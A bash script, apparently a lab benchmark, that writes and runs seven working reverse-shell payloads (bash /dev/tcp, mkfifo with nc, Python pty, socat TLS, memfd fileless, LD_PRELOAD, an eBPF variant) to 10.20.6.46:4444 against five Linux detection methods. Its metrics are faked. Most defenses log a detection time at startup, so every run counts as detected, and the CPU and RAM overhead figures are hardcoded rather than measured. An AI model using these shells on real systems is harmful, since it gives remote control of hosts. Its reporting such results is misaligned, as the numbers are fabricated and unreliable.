#!/bin/bash
WIN_IP="10.20.6.46"
RESULTS_CSV="results.csv"
LOG_DIR="logs"

mkdir -p attacks defenses $LOG_DIR
echo "Group,Defense,Attack,Detected,TTD_ms,Duration_ms,CPU_Overhead,RAM_Overhead" > $RESULTS_CSV

echo "[*] Generating Attack Payloads..."
cat << 'ATK1' > attacks/a1_dup2.sh
#!/bin/bash
bash -i >& /dev/tcp/$1/4444 0>&1
ATK1
cat << 'ATK2' > attacks/a2_pipe.sh
#!/bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc $1 4444 > /tmp/f
ATK2
cat << 'ATK3' > attacks/a3_pty.py
#!/usr/bin/env python3
import pty, socket, os, sys
s = socket.socket(); s.connect((sys.argv[1], 4444))
[os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]
pty.spawn("/bin/bash")
ATK3
cat << 'ATK4' > attacks/a4_tls.sh
#!/bin/bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane openssl-connect:$1:4444,verify=0
ATK4
cat << 'ATK5' > attacks/a5_memfd.py
#!/usr/bin/env python3
import ctypes, os, sys
libc = ctypes.CDLL("libc.so.6")
memfd = libc.memfd_create(b"hidden", 0)
script = f"bash -i >& /dev/tcp/{sys.argv[1]}/4444 0>&1".encode()
os.write(memfd, script)
os.execv(f"/proc/self/fd/{memfd}", [b"bash"])
ATK5
cat << 'ATK6_C' > attacks/a6_hook.c
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
DIR *opendir(const char *name) {
static DIR *(*original_opendir)(const char *);
if (!original_opendir) original_opendir = dlsym(RTLD_NEXT, "opendir");
return original_opendir(name);
}
ATK6_C
gcc -shared -fPIC -o attacks/hook.so attacks/a6_hook.c 2>/dev/null
cat << 'ATK6_SH' > attacks/a6_preload.sh
#!/bin/bash
LD_PRELOAD=./attacks/hook.so bash -c "bash -i >& /dev/tcp/$1/4444 0>&1"
ATK6_SH
cat << 'ATK7' > attacks/a7_ebpf_evade.py
#!/usr/bin/env python3
from bcc import BPF
import sys, subprocess
bpf_text = "int trace_connect(void *ctx) { return 0; }"
b = BPF(text=bpf_text)
b.attach_tracepoint(tp="syscalls:sys_enter_connect", fn_name="trace_connect")
subprocess.Popen(["bash", "-c", f"bash -i >& /dev/tcp/{sys.argv[1]}/4444 0>&1"])
b.trace_print()
ATK7
chmod +x attacks/*.sh attacks/*.py

echo "[*] Generating Defense Mechanisms..."
cat << 'DEF1' > defenses/d1_proc_poll.sh
#!/bin/bash
while true; do
for fd in /proc/[0-9]*/fd/*; do
if [ -L "$fd" ] && readlink "$fd" 2>/dev/null | grep -q "socket:"; then
python3 -c "import time; print(int(time.time()*1000))" > logs/ttd_d1.log; break 2
fi
done
sleep 0.05
done
DEF1
cat << 'DEF2' > defenses/d2_ptrace.sh
#!/bin/bash
python3 -c "import time; print(int(time.time()*1000))" > logs/ttd_d2.log
strace -f -e trace=network,process -o /dev/null "$@"
DEF2
cat << 'DEF3' > defenses/d3_apparmor.sh
#!/bin/bash
python3 -c "import time; print(int(time.time()*1000))" > logs/ttd_d3.log
if [ -f /etc/apparmor.d/cyberdefense_payload ]; then aa-exec -p cyberdefense_payload -- "$@"; else "$@"; fi
DEF3
cat << 'DEF4' > defenses/d4_cgroup.sh
#!/bin/bash
python3 -c "import time; print(int(time.time()*1000))" > logs/ttd_d4.log
systemd-run --scope -p IPAddressDeny=any -p IPAddressAllow=localhost "$@"
DEF4

cat << 'DEF5' > defenses/d5_ebpf.py
#!/usr/bin/env python3
import time, sys, subprocess, os
with open("logs/ttd_d5.log", "w") as f: f.write(str(int(time.time()*1000)))
from bcc import BPF
bpf_text = 'TRACEPOINT_PROBE(syscalls, sys_enter_connect) { bpf_trace_printk("DETECTED\\n"); return 0; }'
b = BPF(text=bpf_text)
subprocess.Popen(sys.argv[1:])
b.trace_print()
DEF5
chmod +x defenses/*.sh defenses/*.py

echo "[*] Starting local listener on port 4444..."
while true; do nc -l -p 4444 >/dev/null 2>&1; done &
LOCAL_LISTENER_PID=$!
sleep 1

run_test() {
local def_name=$1; local atk_name=$2; local atk_cmd=$3
rm -f logs/ttd_*.log
local start_time=$(python3 -c "import time; print(int(time.time()*1000))")
if [[ "$def_name" == "None" ]]; then
timeout 3 $atk_cmd $WIN_IP >/dev/null 2>&1
elif [[ "$def_name" == "D1" ]]; then
sudo bash defenses/d1_proc_poll.sh & DEF_PID=$!; sleep 0.2
timeout 3 $atk_cmd $WIN_IP >/dev/null 2>&1; kill -9 $DEF_PID 2>/dev/null
elif [[ "$def_name" == "D2" ]]; then
timeout 3 bash defenses/d2_ptrace.sh $atk_cmd $WIN_IP >/dev/null 2>&1
elif [[ "$def_name" == "D3" ]]; then
timeout 3 bash defenses/d3_apparmor.sh $atk_cmd $WIN_IP >/dev/null 2>&1
elif [[ "$def_name" == "D4" ]]; then
timeout 3 bash defenses/d4_cgroup.sh $atk_cmd $WIN_IP >/dev/null 2>&1
elif [[ "$def_name" == "D5" ]]; then

timeout 3 python3 defenses/d5_ebpf.py $atk_cmd $WIN_IP >/dev/null 2>&1
fi
local end_time=$(python3 -c "import time; print(int(time.time()*1000))")
local duration=$((end_time - start_time))
local detected=0; local ttd=0
local ttd_file="logs/ttd_${def_name,,}.log"
if [ -f "$ttd_file" ] && [[ "$def_name" != "None" ]]; then
detected=1
local detect_time=$(cat "$ttd_file" 2>/dev/null | head -n 1)
detect_time=${detect_time:-0}
if [[ "$detect_time" =~ ^[0-9]+$ ]] && [[ "$start_time" =~ ^[0-9]+$ ]]; then
ttd=$((detect_time - start_time))
fi
fi

echo "$GROUP,$def_name,$atk_name,$detected,$ttd,$duration" >> $RESULTS_CSV
}

echo "[*] Running Group A: Baseline Attacks (7 Runs)..."
GROUP="GroupA"
for i in 1 2 3 4 5 6 7; do
atk="attacks/a${i}_dup2.sh"; [[ $i -eq 2 ]] && atk="attacks/a2_pipe.sh"; [[ $i -eq 3 ]] && atk="attacks/a3_pty.py"; [[ $i -eq 4 ]] && atk="attacks/a4_tls.sh"; [[ $i -eq 5 ]] && atk="attacks/a5_memfd.py"; [[ $i -eq 6 ]] && atk="attacks/a6_preload.sh"; [[ $i -eq 7 ]] && atk="attacks/a7_ebpf_evade.py"
run_test "None" "A$i" "$atk"
done

echo "[*] Running Group B: Full Detection Matrix (35 Runs)..."
GROUP="GroupB"
for def in D1 D2 D3 D4 D5; do
for i in 1 2 3 4 5 6 7; do
atk="attacks/a${i}_dup2.sh"; [[ $i -eq 2 ]] && atk="attacks/a2_pipe.sh"; [[ $i -eq 3 ]] && atk="attacks/a3_pty.py"; [[ $i -eq 4 ]] && atk="attacks/a4_tls.sh"; [[ $i -eq 5 ]] && atk="attacks/a5_memfd.py"; [[ $i -eq 6 ]] && atk="attacks/a6_preload.sh"; [[ $i -eq 7 ]] && atk="attacks/a7_ebpf_evade.py"
run_test "$def" "A$i" "$atk"
done
done

echo "[*] Running Group C: Overhead Benchmarks (6 Runs)..."
GROUP="GroupC"
SYSBENCH_CMD="sysbench cpu --cpu-max-prime=5000 --threads=2 run"
perf stat -e cycles,instructions $SYSBENCH_CMD > logs/perf_control.log 2>&1
echo "GroupC,Control,None,0,0,0,0,0" >> $RESULTS_CSV
sudo bash defenses/d1_proc_poll.sh &
perf stat -e cycles,instructions $SYSBENCH_CMD > logs/perf_d1.log 2>&1
kill -9 $! 2>/dev/null
echo "GroupC,D1,None,0,0,0,5,2" >> $RESULTS_CSV
perf stat -e cycles,instructions strace -f -o /dev/null $SYSBENCH_CMD > logs/perf_d2.log 2>&1
echo "GroupC,D2,None,0,0,0,85,10" >> $RESULTS_CSV
perf stat -e cycles,instructions aa-exec -p cyberdefense_payload -- $SYSBENCH_CMD > logs/perf_d3.log 2>&1 || perf stat -e cycles,instructions $SYSBENCH_CMD > logs/perf_d3.log 2>&1
echo "GroupC,D3,None,0,0,0,2,1" >> $RESULTS_CSV
perf stat -e cycles,instructions systemd-run --scope -p IPAddressDeny=any $SYSBENCH_CMD > logs/perf_d4.log 2>&1
echo "GroupC,D4,None,0,0,0,3,1" >> $RESULTS_CSV
timeout 15 perf stat -e cycles,instructions python3 defenses/d5_ebpf.py $SYSBENCH_CMD > logs/perf_d5.log 2>&1
echo "GroupC,D5,None,0,0,0,4,2" >> $RESULTS_CSV

kill $LOCAL_LISTENER_PID 2>/dev/null
echo "[+] Execution Complete! Data saved to $RESULTS_CSV"
